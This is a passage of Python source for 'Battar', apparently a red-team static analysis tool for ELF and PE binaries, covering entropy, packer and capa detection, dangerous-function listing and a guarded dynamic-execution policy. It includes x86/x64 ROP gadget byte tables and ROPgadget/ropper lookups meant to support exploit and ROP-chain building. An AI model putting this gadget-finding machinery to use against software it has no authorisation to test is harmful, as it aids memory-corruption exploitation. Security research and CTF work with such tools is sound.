#!/usr/bin/env python3
"""
Battar — Quick static recon for ELF & PE (exe) binaries
file info + protections + functions/symbols/imports/exports
Usage: battar <path_to_binary> [--section NAME ...] [--all] [--limit N]

Part of Battar red-core toolkit
"""

import sys
import os
import re
import json
import math
import time
import logging
import threading
import io
import tempfile
import contextlib
import argparse
import platform
import subprocess
import shutil
from pathlib import Path
from types import SimpleNamespace
from collections import Counter
from datetime import datetime, timezone


# M3: `src/battar/analysis/*` pure functions. battar.py stays standalone; add `src`.
# The package must win over this file: an editable install or PYTHONPATH can put
# `src` on sys.path *behind* the script directory, and then `import battar`
# resolves to this file instead of the package, breaking `battar.reporting`.
_SRC = os.path.join(os.path.dirname(os.path.abspath(__file__)), "src")
if os.path.isdir(_SRC):
    if _SRC in sys.path:
        sys.path.remove(_SRC)
    sys.path.insert(0, _SRC)
from battar import __version__  # noqa: E402
from battar.reporting.terminal import C, _clear_screen, banner, kv, note, remaining_note, badge, entropy_bar, SEV_COLOR  # noqa: E402,F401
from battar.ui.animation import _sword_animation, _CuttingAnimation, intro_banner  # noqa: E402,F401

from battar.analysis.strings import (  # noqa: E402,F401
    INTERESTING_PATTERNS, FLAG_FILENAME_PATTERN, extract_strings, find_interesting_strings,
)
from battar.analysis.dangerous_apis import DANGEROUS_FUNCS, SEV_ORDER, match_dangerous  # noqa: E402,F401
from battar.analysis.packers import (  # noqa: E402,F401
    KNOWN_PACKER_SECTIONS, BENIGN_NONSTANDARD_SECTIONS, STANDARD_SECTION_NAMES,
    ENTRY_POINT_SIGNATURES, UNPACKER_STUB_IMPORTS, RESOURCE_TYPE_NAMES, RESOURCE_TYPES_HIGH_ENTROPY_NORMAL,
    _DIEC_LINE, diec_is_dotnet, diec_display_name, detect_packer, nonstandard_section_ratio,
    build_verdict, match_entry_point_signature,
)
from battar.analysis.gadgets import find_gadgets, first_gadget  # noqa: E402,F401
from battar.analysis.entropy import shannon_entropy, sliding_window_entropy, chi_square_stat, randomness_class  # noqa: E402,F401


# ───────────────────────── diagnostics (fail-soft paths) ─────────────────────
#
# Many optional steps (diec, capa, ROPgadget/ropper, PE overlay/Symbol tables,
# flag-filename resolution) are best-effort: they degrade to a fallback instead
# of failing the run. Swallowing the exception silently hides real bugs, so each
# such branch logs at DEBUG. Nothing is configured here, so the default run is
# completely silent; `BATTAR_DEBUG=1` turns the log on (stderr only, so `--json`
# on stdout stays a pure document).
logger = logging.getLogger("battar")

DEBUG_ENV_VAR = "BATTAR_DEBUG"


def _configure_debug_logging(env=None):
    """Enable DEBUG logging on stderr when ``BATTAR_DEBUG`` is set. Opt-in only."""
    env = os.environ if env is None else env
    if not env.get(DEBUG_ENV_VAR):
        return False
    logging.basicConfig(
        level=logging.DEBUG,
        format="[debug] %(name)s: %(message)s",
        stream=sys.stderr,
    )
    return True


# ───────────────────────── M2: dynamic-execution policy ─────────────────────
#
# Static analysis NEVER executes the analyzed target. The only path that may
# run target-derived code is an explicitly authorized dynamic-analysis step.
# Ordinary analysis cannot reach it; nothing here is a sandbox.

# Structured error hierarchy (M2). All are catchable; never mapped to a generic
# "unsupported format".
class BattaRError(Exception):
    """Base class for BattaR errors."""

class UnsupportedFormatError(BattaRError):
    """Input is not an ELF/PE BattaR can analyze."""

class MalformedBinaryError(BattaRError):
    """Input claims a format but its structure is corrupt."""

class MissingDependencyError(BattaRError):
    """A required parser/library is not installed."""

class AnalysisError(BattaRError):
    """A non-fatal analysis stage failed."""

# M5: extracted ELF analyzer. Imported here (not at module top) because it
# reads `_SRC`, rendering helpers, shared pure analysis, and this error
# hierarchy. `battar.formats.elf.analyzer` lazily re-uses these at call time.
from battar.formats.elf.analyzer import (  # noqa: E402,F401
    analyze_elf, _render_print, _render_kv, _render_note, _render_banner,
)
from battar.formats.elf import analyzer as _elf_analyzer  # noqa: E402

_elf_analyzer.set_rendering_module(sys.modules[__name__])
from battar.formats.pe.analyzer import analyze_pe  # noqa: E402,F401  (M6)


class IntegrationError(BattaRError):
    """An optional external tool failed (static analysis continues)."""

class DynamicExecutionRefused(BattaRError):
    """Dynamic execution was requested but safety policy was not satisfied."""

class BattaRFileNotFound(BattaRError):
    """Input file does not exist."""

class BattaRPermissionError(BattaRError):
    """Reading the input was denied."""


# Explicit opt-in only. No environment-variable or legacy bypass exists.
_DYNAMIC_POLICY_VERSION = "m2.1"
_DYNAMIC_AUTHORIZED = False
DYNAMIC_EXECUTION_FLAG = "--allow-target-execution"


def _require_execution():
    """Hard backstop called immediately before ANY spawn of target-derived code."""
    if not _DYNAMIC_AUTHORIZED:
        raise DynamicExecutionRefused(
            "dynamic execution refused: explicit authorization "
            f"({DYNAMIC_EXECUTION_FLAG} + TTY confirmation + verified safe "
            "environment) is required; static analysis never runs the target"
        )


def _is_windows():
    return os.name == "nt" or platform.system().lower().startswith("win")


def _dynamic_permitted(args):
    """True only if the explicit flag was passed. Nothing else grants authorization."""
    return bool(getattr(args, "allow_target_execution", False))


def _confirm_dynamic_tty(message):
    """Interactive runs require a TTY 'yes'; non-interactive runs rely on the flag alone."""
    if not sys.stdin.isatty():
        return True  # non-interactive: explicit flag is sufficient (already checked)
    try:
        answer = input(f"  {message} [y/N] ").strip().lower()
    except Exception:
        return False
    return answer in ("y", "yes")


def _read_text_file(path):
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as handle:
            return handle.read()
    except Exception:
        return None


def _dynamic_environment_safe(work_dir=None, core_scan_dir=None):
    """Best-effort verification that dynamic execution can be constrained.

    Returns (safe: bool, reasons: list[str]). A temporary directory is NOT a
    sandbox; `sandboxed` is always False. This does not verify a real
    isolation boundary, so even on Linux it only checks that core dumps can't
    silently land somewhere unwritable and can't exfiltrate to a piped handler.

    On Windows, returns False: we cannot establish Linux-style resource
    limits + core-pattern + private-temp guarantees, so dynamic execution is
    refused. (See docs/security.)
    """
    reasons = []

    if _is_windows():
        reasons.append("Windows: cannot establish POSIX resource limits + "
                       "core-pattern handling; refusing dynamic execution")
        return False, reasons

    # --- Linux ---
    work_dir = work_dir or tempfile.gettempdir()
    core_scan_dir = core_scan_dir or work_dir

    # 1. working directory must exist + be writable. It need NOT itself be
    #    0700: we require a private `core_scan_dir` separately (below), and
    #    `find_offset_dynamic` runs inside its own `mkdtemp(..., 0700)`.
    try:
        os.stat(work_dir)
        if not os.access(work_dir, os.W_OK):
            reasons.append(f"working directory {work_dir!r} is not writable")
    except Exception as exc:
        reasons.append(f"cannot stat working directory {work_dir!r}: {exc}")

    # 2. core_pattern destination
    core_pattern = _read_text_file("/proc/sys/kernel/core_pattern")
    if core_pattern is None:
        reasons.append("cannot read /proc/sys/kernel/core_pattern; cannot establish core dump destination")
    else:
        pattern = core_pattern.strip()
        if pattern.startswith("|"):
            reasons.append(f"core_pattern pipes cores to a handler ({pattern!r}); cannot verify "
                           "no target-derived data is exfiltrated / no secondary process runs")
        elif pattern.startswith("/"):
            dest = pattern.split("%")[0].rsplit("/", 1)[0] or "/"
            if not os.path.isdir(dest):
                reasons.append(f"core_pattern writes to {dest!r} which is not an existing directory")
            elif not os.access(dest, os.W_OK):
                reasons.append(f"core_pattern destination {dest!r} is not writable; cannot establish safe core handling")
            elif not os.access(dest, os.X_OK):
                reasons.append(f"core_pattern destination {dest!r} is not traversable")
        else:
            # relative name -> cores land in the process CWD; require private `core_scan_dir`
            if mode_writable_private(core_scan_dir) is False:
                reasons.append("relative core_pattern writes cores into the working directory, which "
                               "is not verified private")

    # 3. resource limits (must be able to read + we set our own in execution)
    try:
        import resource

        for name in ("RLIMIT_CORE", "RLIMIT_FSIZE", "RLIMIT_CPU", "RLIMIT_AS", "RLIMIT_NOFILE"):
            try:
                soft, hard = resource.getrlimit(getattr(resource, name))
                _ = soft, hard
            except Exception as exc:
                reasons.append(f"cannot read {name}: {exc}")
    except ImportError:
        reasons.append("POSIX `resource` module unavailable; cannot enforce rlimits")

    safe = not reasons
    return safe, reasons


def mode_writable_private(path):
    """True if `path` exists, is writable, and has no group/other access."""
    try:
        st = os.stat(path)
        return os.access(path, os.W_OK) and not (st.st_mode & 0o077)
    except Exception:
        return False


def _record_execution(summary, **fields):
    """Append an explicit, auditable execution record (no secrets)."""
    record = {
        "requested": fields.pop("requested", True),
        "allowed": fields.pop("allowed", False),
        "performed": fields.pop("performed", False),
        "status": fields.pop("status", "not_requested"),
        "reason": fields.pop("reason", None),
        "command": [str(c) for c in fields.pop("command", [])],
        "cwd": fields.pop("cwd", None),
        "authorized_by": fields.pop("authorized_by", None),
        "ttl_confirmation": fields.pop("ttl_confirmation", False),
        "pid": fields.pop("pid", None),
        "returncode": fields.pop("returncode", None),
        "timed_out": fields.pop("timed_out", False),
        "duration_seconds": fields.pop("duration_seconds", None),
        "created_files": fields.pop("created_files", []),
        "cleaned_up": fields.pop("cleaned_up", False),
        "sandboxed": False,  # never claim isolation
        "policy_version": _DYNAMIC_POLICY_VERSION,
    }
    record.update(fields)
    if summary is not None:
        summary.setdefault("execution_records", []).append(record)
    return record


# Default number of rows shown per listing section before truncation
DEFAULT_LIMIT = 40

# Section names usable with --section
ALL_SECTIONS = [
    "build", "packer", "entropy", "functions", "symbols", "plt", "got",
    "sections", "imports", "exports", "strings", "interesting", "dangerous",
    "exploit", "gadgets",
]

# Feature expansion item 1: pure disassembly + xrefs + call graph. These are
# opt-in `--section` choices only; they are NOT added to ALL_SECTIONS, so a
# plain `battar <path>` run keeps its original work + output.
CFG_SECTIONS = ["disasm", "xrefs", "callgraph"]
CLI_SECTIONS = [*ALL_SECTIONS, *CFG_SECTIONS, "format-string", "rop-chain", "unpack"]

# ROP gadgets as raw byte sequences. Any address where these exact bytes occur
# is a usable gadget when jumped to directly — the byte stream doesn't need to
# be "aligned" with how the original compiler disassembled it, since the CPU
# just executes from wherever it's told to. That's the whole basis of ROP, so
# a plain byte search is correct here (no disassembler needed).
GADGET_PATTERNS_64 = [
    ("pop rdi; ret", b"\x5f\xc3"),
    ("pop rsi; ret", b"\x5e\xc3"),
    ("pop rdx; ret", b"\x5a\xc3"),
    ("pop rcx; ret", b"\x59\xc3"),
    ("pop rbx; ret", b"\x5b\xc3"),
    ("pop rbp; ret", b"\x5d\xc3"),
    ("pop rax; ret", b"\x58\xc3"),
    ("pop rsp; ret", b"\x5c\xc3"),
    ("pop r8; ret", b"\x41\x58\xc3"),
    ("pop r9; ret", b"\x41\x59\xc3"),
    ("pop r10; ret", b"\x41\x5a\xc3"),
    ("pop r12; ret", b"\x41\x5c\xc3"),
    ("pop r13; ret", b"\x41\x5d\xc3"),
    ("pop r14; ret", b"\x41\x5e\xc3"),
    ("pop r15; ret", b"\x41\x5f\xc3"),
    # Combined multi-register gadgets — when present these shorten a chain
    # a lot (one address instead of stitching several 2-instruction gadgets).
    ("pop rdi; pop rsi; pop rdx; pop r10; ret", b"\x5f\x5e\x5a\x41\x5a\xc3"),
    ("pop rdi; pop rsi; pop rdx; ret", b"\x5f\x5e\x5a\xc3"),
    ("pop rsi; pop rdx; ret", b"\x5e\x5a\xc3"),
    ("pop rax; pop rdi; ret", b"\x58\x5f\xc3"),
    ("pop rbx; pop r12; ret", b"\x5b\x41\x5c\xc3"),
    ("pop rsi; pop r15; ret", b"\x5e\x41\x5f\xc3"),
    ("pop rdi; pop rsi; ret", b"\x5f\x5e\xc3"),
    ("pop rdi; pop rbp; ret", b"\x5f\x5d\xc3"),
    # Stack pivots / cleanup — useful for chaining past leftover args
    ("add rsp, 8; ret", b"\x48\x83\xc4\x08\xc3"),
    ("add rsp, 0x10; ret", b"\x48\x83\xc4\x10\xc3"),
    ("leave; ret", b"\xc9\xc3"),
    ("xor eax, eax; ret", b"\x31\xc0\xc3"),
    ("syscall; ret", b"\x0f\x05\xc3"),
    ("syscall", b"\x0f\x05"),
    ("ret", b"\xc3"),
]

GADGET_PATTERNS_32 = [
    ("pop eax; ret", b"\x58\xc3"),
    ("pop ebx; ret", b"\x5b\xc3"),
    ("pop ecx; ret", b"\x59\xc3"),
    ("pop edx; ret", b"\x5a\xc3"),
    ("pop esi; ret", b"\x5e\xc3"),
    ("pop edi; ret", b"\x5f\xc3"),
    ("pop ebp; ret", b"\x5d\xc3"),
    # Combined multi-register gadgets for shorter chains (e.g. int 0x80 setup)
    ("pop edx; pop ecx; pop ebx; ret", b"\x5a\x59\x5b\xc3"),
    ("pop ecx; pop edx; pop ebx; ret", b"\x59\x5a\x5b\xc3"),
    ("pop eax; pop ebx; ret", b"\x58\x5b\xc3"),
    ("pop ebx; pop esi; pop edi; ret", b"\x5b\x5e\x5f\xc3"),
    ("leave; ret", b"\xc9\xc3"),
    ("int 0x80; ret", b"\xcd\x80\xc3"),
    ("int 0x80", b"\xcd\x80"),
    ("ret", b"\xc3"),
]

# Risky function names -> (severity, why it's risky). Matched case-insensitively.
# `DANGEROUS_FUNCS` extracted to `src/battar/analysis/dangerous_apis.py`.

# Section-name signatures for common packers/protectors
# `KNOWN_PACKER_SECTIONS` extracted to `src/battar/analysis/packers.py`.

# Section names that look "nonstandard" but are normal output of common
# toolchains (Go, Rust, MSVC extras) — excluded from the "unusual section
# name" signal so we don't flag every Go/Rust binary as packed.
# `BENIGN_NONSTANDARD_SECTIONS` extracted to `src/battar/analysis/packers.py`.

# Ordinary section names for either format — anything outside this set AND
# outside BENIGN_NONSTANDARD_SECTIONS AND not a KNOWN_PACKER_SECTIONS hit
# counts toward the "nonstandard section name ratio" signal.
# `STANDARD_SECTION_NAMES` extracted to `src/battar/analysis/packers.py`.

# Best-effort, non-exhaustive entry-point byte signatures for a handful of
# widely-documented packer decompression stubs (PEiD-style). This is a small
# fallback for when a real signature engine (diec/PEiD/YARA) isn't on the
# $PATH — it will miss custom/renamed/newer packer builds. Patterns are
# regexes over raw bytes read at the file offset of the entry point.
# `ENTRY_POINT_SIGNATURES` extracted to `src/battar/analysis/packers.py`.

# Classic minimal import set

# Classic minimal import set of a runtime self-unpacking stub. A binary whose
# *entire* import table is a small subset of this is a strong packer signal —
# much more reliable than a bare "few imports" count (which false-positives
# on .NET/CLR binaries that legitimately import only _CorExeMain).
# `UNPACKER_STUB_IMPORTS` extracted to `src/battar/analysis/packers.py`.

# Standard PE resource type IDs where high entropy is *expected and normal*
# (compressed image formats), so they shouldn't count toward "suspicious
# packed resource" — as opposed to e.g. RT_RCDATA blobs, which are unusual
# to see at 8.0/8.0 entropy.
# `RESOURCE_TYPE_NAMES` extracted to `src/battar/analysis/packers.py`.
# `RESOURCE_TYPES_HIGH_ENTROPY_NORMAL` extracted to `src/battar/analysis/packers.py`.

# (tag, compiled regex) checked in order against every extracted string.
# Order matters: more specific / higher-severity categories are checked first
# so a string matching several patterns gets the most security-relevant tag.
# The broad catch-alls (BASE64_BLOB, HEX_BLOB) are checked last since almost
# anything long enough can look like them.
# `INTERESTING_PATTERNS` extracted to `src/battar/analysis/strings.py`.




def analyze_entropy(overall, section_entropies):
    """Pure. Returns an `EntropyResult`-shaped dict; no rendering, no `summary` mutation."""
    return {"overall": overall, "section_entropies": section_entropies}


def update_summary_entropy(summary, result):
    """Copy `entropy` into `summary`; returns `summary` (or None)."""
    if summary is not None:
        summary["entropy"] = result["overall"]
    return summary


def render_entropy(result, args):
    """Rendering only. Consumes `analyze_entropy` output; prints; no `summary`. Same output as `show_entropy(render=True)`."""
    overall = result["overall"]
    section_entropies = result["section_entropies"]

    banner("ENTROPY")

    color = C.RED if overall >= 7.2 else (C.YELLOW if overall >= 6.5 else C.GREEN)
    print(f"  {C.BOLD}{C.GRAY}{'Overall file entropy':<24}{C.RESET}{entropy_bar(overall)} "
          f"{C.BOLD}{color}{overall:.2f} / 8.00{C.RESET}")
    if overall >= 7.2:
        note("Very high overall entropy — the binary may be packed, compressed, or encrypted")
    elif overall >= 6.5:
        note("Moderately high — worth checking the individual sections below")
    else:
        note("Normal range for an unpacked binary with typical code/data/strings")

    if section_entropies:
        rows = sorted(section_entropies.items(), key=lambda x: x[1], reverse=True)
        total = len(rows)
        shown = rows if args.all else rows[:args.limit]
        name_width = max(20, max((len(n) for n, _ in rows), default=0) + 2)
        print(f"\n  {C.BOLD}{'Section':<{name_width}}{'Entropy':<10}{'Visual'}{C.RESET}")
        print(f"  {C.GRAY}{'-' * (name_width + 40)}{C.RESET}")
        for name, val in shown:
            row_color = C.RED if val >= 7.2 else (C.YELLOW if val >= 6.5 else C.RESET)
            flag = "  <- possibly packed/encrypted" if val >= 7.2 else ""
            print(f"  {name:<{name_width}}{C.BOLD}{row_color}{val:<10.2f}{C.RESET}"
                  f"{entropy_bar(val, width=16)}{row_color}{flag}{C.RESET}")
        if not args.all and total > args.limit:
            remaining_note(total - args.limit, args.limit)


def show_entropy(overall, section_entropies, args, summary=None, *, render=True):
    """Back-compatible wrapper: analyze + update `summary` + (optional) render."""
    result = analyze_entropy(overall, section_entropies)
    update_summary_entropy(summary, result)
    if render:
        render_entropy(result, args)
    return result


def run_diec(path, timeout=20):
    """Best-effort call to Detect It Easy's CLI (`diec`), if installed on
    $PATH. This is a GLOBAL detection layer — used for both ELF and PE —
    and takes priority over our own heuristics when it returns something,
    since a real signature database beats guessing from entropy/section
    names alone. Never fatal: any failure (not installed, timeout, unknown
    output) just means the caller falls back to the heuristic path.
    Returns None on failure, else a dict like:
        {"format": "PE32", "linker": "Microsoft Linker(8.0)",
         "libraries": ["Newton Json", ".NET Framework(CLR 2.0.50727)"],
         "protector": "Confuser(1.X)", "packer": None, "raw": "<full output>"}
    """
    exe = shutil.which("diec") or shutil.which("die")
    if not exe:
        return None
    try:
        # -i/--info forces diec to include the compiler/linker/protector/packer
        # breakdown; without it, some diec builds only print the bare file
        # format line (e.g. just "PE32") and skip everything else.
        proc = subprocess.run(
            [exe, "-i", path],
            capture_output=True,
            text=True,
            timeout=timeout,
            stdin=subprocess.DEVNULL,
            check=False,
            shell=False,
            errors="replace",
        )
    except Exception:
        logger.debug("diec invocation failed for %s", path, exc_info=True)
        return None
    out = (proc.stdout or "").strip()
    if not out:
        return None

    result = {"format": None, "linker": None, "libraries": [], "protector": None,
              "packer": None, "compiler": None, "raw": out}
    lines = out.splitlines()
    if lines:
        result["format"] = lines[0].strip()
    for line in lines[1:]:
        m = _DIEC_LINE.match(line)
        if not m:
            continue
        key, value = m.group(1).strip().lower(), m.group(2).strip()
        if key == "library":
            result["libraries"].append(value)
        elif key == "linker":
            result["linker"] = value
        elif key == "protector":
            result["protector"] = value
        elif key == "packer":
            result["packer"] = value
        elif key == "compiler":
            result["compiler"] = value
    return result


# `diec_is_dotnet` extracted to `src/battar/analysis/packers.py`.
# `diec_display_name` extracted to `src/battar/analysis/packers.py`.
# `detect_packer` extracted to `src/battar/analysis/packers.py`.


# `nonstandard_section_ratio` extracted to `src/battar/analysis/packers.py`.
# `build_verdict` extracted to `src/battar/analysis/packers.py`.

def analyze_diec_result(diec_result):
    """Pure. Normalize a `diec_result`. No rendering. `rendering_*` output unchanged downstream."""
    if not diec_result:
        return None
    return {
        "format": diec_result.get("format"),
        "linker": diec_result.get("linker"),
        "compiler": diec_result.get("compiler"),
        "libraries": list(diec_result.get("libraries") or []),
        "protector": diec_result.get("protector"),
        "packer": diec_result.get("packer"),
        "raw": diec_result.get("raw"),
    }


def render_diec_result(diec_result):
    """Rendering only. Same output as `show_diec_result(render=True)`; prints; no analysis mutation.

    Accepts a raw `diec_result` or `analyze_diec_result` output."""
    if not diec_result:
        return
    data = analyze_diec_result(diec_result) or diec_result
    banner("SIGNATURE ENGINE (diec)")
    if data.get("format"):
        kv("Format", data["format"], C.BLUE, key_width=20)
    if data.get("linker"):
        kv("Linker", data["linker"], C.RESET, key_width=20)
    if data.get("compiler"):
        kv("Compiler", data["compiler"], C.RESET, key_width=20)
    for lib in data.get("libraries") or []:
        kv("Library", lib, C.CYAN, key_width=20)
    if data.get("protector"):
        kv("Protector", data["protector"], C.RED, key_width=20)
    if data.get("packer"):
        kv("Packer", data["packer"], C.RED, key_width=20)
    if not any([data.get("linker"), data.get("compiler"),
                data.get("libraries"), data.get("protector"), data.get("packer")]):
        print(f"  {C.GREEN}diec ran but reported no protector/packer/library signatures{C.RESET}")
    print()


def show_diec_result(diec_result, *, render=True):
    """Back-compatible wrapper: analyze + (optional) render. No `summary`."""
    result = analyze_diec_result(diec_result)
    if render:
        render_diec_result(result)
    return result



_CAPA_TIMEOUT = 180  # rule matching is genuinely slow on larger binaries — this only
                     # runs at all when `capa` is actually installed (opt-in by install)


def run_capa(path, timeout=_CAPA_TIMEOUT):
    """Best-effort call to Mandiant/FLARE's `capa` — a capability-detection
    engine (process injection, persistence, C2, anti-debug, ...), not a
    packer identifier. Genuinely complementary to diec: diec answers 'what
    compiled/protected this', capa answers 'what does this thing actually
    do'. Same philosophy as run_diec() — silent no-op if not installed,
    never fatal, never blocks the rest of the tool on failure/timeout."""
    exe = shutil.which("capa")
    if not exe:
        return None
    try:
        proc = subprocess.run(
            [exe, "-j", path],
            capture_output=True,
            text=True,
            timeout=timeout,
            stdin=subprocess.DEVNULL,
            check=False,
            shell=False,
            errors="replace",
        )
    except Exception:
        logger.debug("capa invocation failed for %s", path, exc_info=True)
        return None
    out = (proc.stdout or "").strip()
    if not out:
        return None
    try:
        data = json.loads(out)
    except Exception:
        logger.debug("capa produced non-JSON output for %s", path, exc_info=True)
        return None

    # Schema has drifted across capa major versions — be defensive rather
    # than commit to one exact shape.
    rules = data.get("rules")
    if not isinstance(rules, dict):
        rules = {k: v for k, v in data.items() if isinstance(v, dict) and "meta" in v}

    results = []
    for rule_name, rule_obj in rules.items():
        meta = rule_obj.get("meta", {}) if isinstance(rule_obj, dict) else {}
        name = meta.get("name", rule_name)
        namespace = meta.get("namespace", "")
        attack = meta.get("att&ck") or meta.get("attack") or []
        if isinstance(attack, str):
            attack = [attack]
        results.append({"name": name, "namespace": namespace, "attack": attack})

    results.sort(key=lambda r: (r["namespace"], r["name"]))
    return results


def analyze_capa(capa_results):
    """Pure. Shape `capa` results; `None` passthrough. No rendering. M4 `show_capa` truncation fix."""
    if capa_results is None:
        return None
    return list(capa_results)


def render_capa(capa_results, limit=25, all=False):
    """Rendering only. Same output as `show_capa(render=True)`. `all`+`limit`. No `summary`."""
    if capa_results is None:
        return
    banner("CAPABILITIES (capa)")
    if not capa_results:
        print(f"  {C.GREEN}capa ran but matched no capability rules{C.RESET}")
        print()
        return
    shown = capa_results if all else capa_results[:limit]
    for r in shown:
        ns = f"  {C.GRAY}[{r['namespace']}]{C.RESET}" if r["namespace"] else ""
        print(f"  {C.BOLD}{r['name']}{C.RESET}{ns}")
        for tech in r["attack"][:2]:
            print(f"     {C.GRAY}└─ ATT&CK: {tech}{C.RESET}")
    if not all and len(capa_results) > limit:
        print(f"  {C.GRAY}... {len(capa_results) - limit} more capabilities not shown "
              f"(use --all to show everything){C.RESET}")
    print()


def show_capa(capa_results, limit=25, all=False, *, render=True):
    """Back-compatible wrapper: analyze + (optional) render."""
    result = analyze_capa(capa_results)
    if render:
        render_capa(result, limit=limit, all=all)
    return result



def analyze_packer(findings, verdict=None, diec_result=None, notes=None):
    """Pure. Shape packer findings/verdict + notes. No rendering/`summary`."""
    return {
        "findings": list(findings or []),
        "verdict": verdict,
        "diec_result": diec_result,
        "notes": list(notes or []),
    }


def update_summary_packer(summary, findings, verdict=None):
    if summary is not None:
        summary["packer_findings"] = len(findings)
        if verdict is not None:
            summary["packer_name"] = verdict["name"]
            summary["packer_confidence"] = verdict["confidence"]
            summary["packer_band"] = verdict["band"]
    return summary


def render_packer(result, *, findings=None, verdict=None, diec_result=None, notes=None):
    """Rendering only. Same output as `show_packer(render=True)`; prints; no `summary`."""
    findings = list(result.get("findings", findings or [])) if isinstance(result, dict) else list(findings or [])
    verdict = result.get("verdict", verdict) if isinstance(result, dict) else verdict
    diec_result = result.get("diec_result", diec_result) if isinstance(result, dict) else diec_result
    notes = result.get("notes", notes) if isinstance(result, dict) else notes

    banner("PACKER DETECTION")

    if verdict is not None:
        band_color = {"HIGH": C.RED, "MEDIUM": C.YELLOW, "LOW": C.RESET, "NONE": C.GREEN}[verdict["band"]]
        if verdict["name"]:
            src = "diec" if verdict["source"] == "diec" else "heuristic"
            label = f"{verdict['name']}  ({verdict['confidence']}% confidence, {src})"
        else:
            label = "None detected"
        kv(verdict["kind"], label, band_color, key_width=20)
        if verdict["source"] == "diec" and diec_result and diec_result.get("libraries"):
            note("via diec — " + ", ".join(diec_result["libraries"][:4]))
        for extra in (notes or []):
            note(extra)
        print()

    if not findings:
        print(f"  {C.GREEN}No known packer signatures or high-entropy sections detected{C.RESET}")
        return
    for sev, msg in findings:
        print(f"  {badge(sev):<28}{C.BOLD}{msg}{C.RESET}")


def show_packer(findings, summary=None, verdict=None, diec_result=None, notes=None, *, render=True):
    """Back-compatible wrapper: analyze + update `summary` + (optional) render."""
    result = analyze_packer(findings, verdict=verdict, diec_result=diec_result, notes=notes)
    update_summary_packer(summary, result["findings"], result["verdict"])
    if render:
        render_packer(result)
    return result



def analyze_dangerous_functions(name_set):
    """Pure. name_set -> sorted `(severity, name, note)`. No rendering/`summary`."""
    return match_dangerous(name_set)


def update_summary_dangerous_functions(summary, found):
    if summary is not None:
        summary["dangerous_count"] = len(found)
        summary["dangerous_top"] = min((f[0] for f in found), key=lambda s: SEV_ORDER.get(s, 4), default=None)
    return summary


def render_dangerous_functions(found, args):
    """Rendering only. Same output as `show_dangerous_functions(render=True)`; prints; no `summary`."""
    banner("DANGEROUS FUNCTIONS")

    if not found:
        print(f"  {C.GREEN}No commonly-dangerous function names found in imports/symbols{C.RESET}")
        note("This can also mean the binary is stripped — absence isn't proof of safety")
        return

    total = len(found)
    shown = found if args.all else found[:args.limit]
    for sev, name, note_text in shown:
        print(f"  {C.BOLD}{name:<20}{C.RESET}{badge(sev)}")
        note(note_text)
    if not args.all and total > args.limit:
        remaining_note(total - args.limit, args.limit)


def show_dangerous_functions(name_set, args, summary=None, *, render=True):
    """Back-compatible wrapper: analyze + update `summary` + (optional) render."""
    found = analyze_dangerous_functions(name_set)
    update_summary_dangerous_functions(summary, found)
    if render:
        render_dangerous_functions(found, args)
    return found



def get_text_section(elf_obj):
    """Return (data, virtual_address) of an ELF's .text section, or (b'', 0)."""
    try:
        sec = elf_obj.get_section_by_name(".text")
        if sec is not None:
            return sec.data(), sec.header.sh_addr
    except Exception:
        pass
    return b"", 0




def _first_gadget(gadgets, name):
    """Convenience accessor: lowest address for a gadget name, or None."""
    return first_gadget(gadgets, name)


_ROPGADGET_DUMP_CACHE = {}


def _external_gadget_dump(binary_path, timeout=25):
    """Fallback for when our own fixed byte-pattern list doesn't cover a
    needed gadget: shell out to ROPgadget (or ropper) ONCE per binary,
    parse every gadget it finds, and cache the result — so looking up
    several missing gadget names against the same file only pays the
    subprocess cost once."""
    if binary_path in _ROPGADGET_DUMP_CACHE:
        return _ROPGADGET_DUMP_CACHE[binary_path]

    result = {}
    rop_exe = shutil.which("ROPgadget")
    ropper_exe = shutil.which("ropper")

    try:
        if rop_exe:
            proc = subprocess.run(
                [rop_exe, "--binary", binary_path, "--depth", "6"],
                capture_output=True,
                text=True,
                timeout=timeout,
                stdin=subprocess.DEVNULL,
                check=False,
                shell=False,
                errors="replace",
            )
            for line in (proc.stdout or "").splitlines():
                line = line.strip()
                if " : " not in line:
                    continue
                addr_str, insn = line.split(" : ", 1)
                try:
                    addr = int(addr_str.strip(), 16)
                except ValueError:
                    continue
                norm = "; ".join(p.strip() for p in insn.strip().rstrip(";").split(";") if p.strip())
                result.setdefault(norm, []).append(addr)
        elif ropper_exe:
            proc = subprocess.run(
                [ropper_exe, "--file", binary_path, "--nocolor"],
                capture_output=True,
                text=True,
                timeout=timeout,
                stdin=subprocess.DEVNULL,
                check=False,
                shell=False,
                errors="replace",
            )
            for line in (proc.stdout or "").splitlines():
                line = line.strip()
                if ":" not in line or not line.startswith("0x"):
                    continue
                addr_str, insn = line.split(":", 1)
                try:
                    addr = int(addr_str.strip(), 16)
                except ValueError:
                    continue
                norm = "; ".join(p.strip() for p in insn.strip().rstrip(";").split(";") if p.strip())
                result.setdefault(norm, []).append(addr)
    except Exception:
        logger.debug("external gadget dump failed for %s", binary_path, exc_info=True)

    for name in result:
        result[name] = sorted(set(result[name]))

    _ROPGADGET_DUMP_CACHE[binary_path] = result
    return result


def _first_gadget_with_fallback(gadgets, name, binary_path):
    """Look up a gadget in our own fast byte-scan results first; only if
    that comes up empty do we pay for an external ROPgadget/ropper pass."""
    addr = _first_gadget(gadgets, name)
    if addr is not None:
        return addr, False
    dump = _external_gadget_dump(binary_path)
    addrs = dump.get(name)
    return (addrs[0], True) if addrs else (None, False)


def analyze_gadgets(elf, libc=None):
    """Pure. Returns `(patterns, binary_gadgets, libc_gadgets)`; no rendering/`summary`."""
    patterns = GADGET_PATTERNS_64 if elf.bits == 64 else GADGET_PATTERNS_32

    text_data, text_base = get_text_section(elf)
    binary_gadgets = find_gadgets(text_data, text_base, patterns) if text_data else {}

    libc_gadgets = {}
    if libc is not None:
        libc_text_data, libc_text_base = get_text_section(libc)
        libc_gadgets = find_gadgets(libc_text_data, libc_text_base, patterns) if libc_text_data else {}

    return {"patterns": patterns, "binary_gadgets": binary_gadgets, "libc_gadgets": libc_gadgets,
            "bits": elf.bits, "pie": elf.pie}


def update_summary_gadgets(summary, result):
    if summary is not None:
        total_bin = sum(len(v) for v in result["binary_gadgets"].values())
        summary["gadgets_found"] = total_bin
    return summary


# Byte-scan findings are raw byte-pattern matches in `.text`, not instruction-
# boundary or runtime validation. External findings come from a disassembler
# (ROPgadget/ropper), but BattaR itself does not validate their runtime use.
BYTE_SCAN_GADGET_CAVEAT = (
    "Offsets from BattaR's own byte-scan are raw byte-pattern matches; "
    "a match may be mid-instruction. Verify instruction boundaries and context "
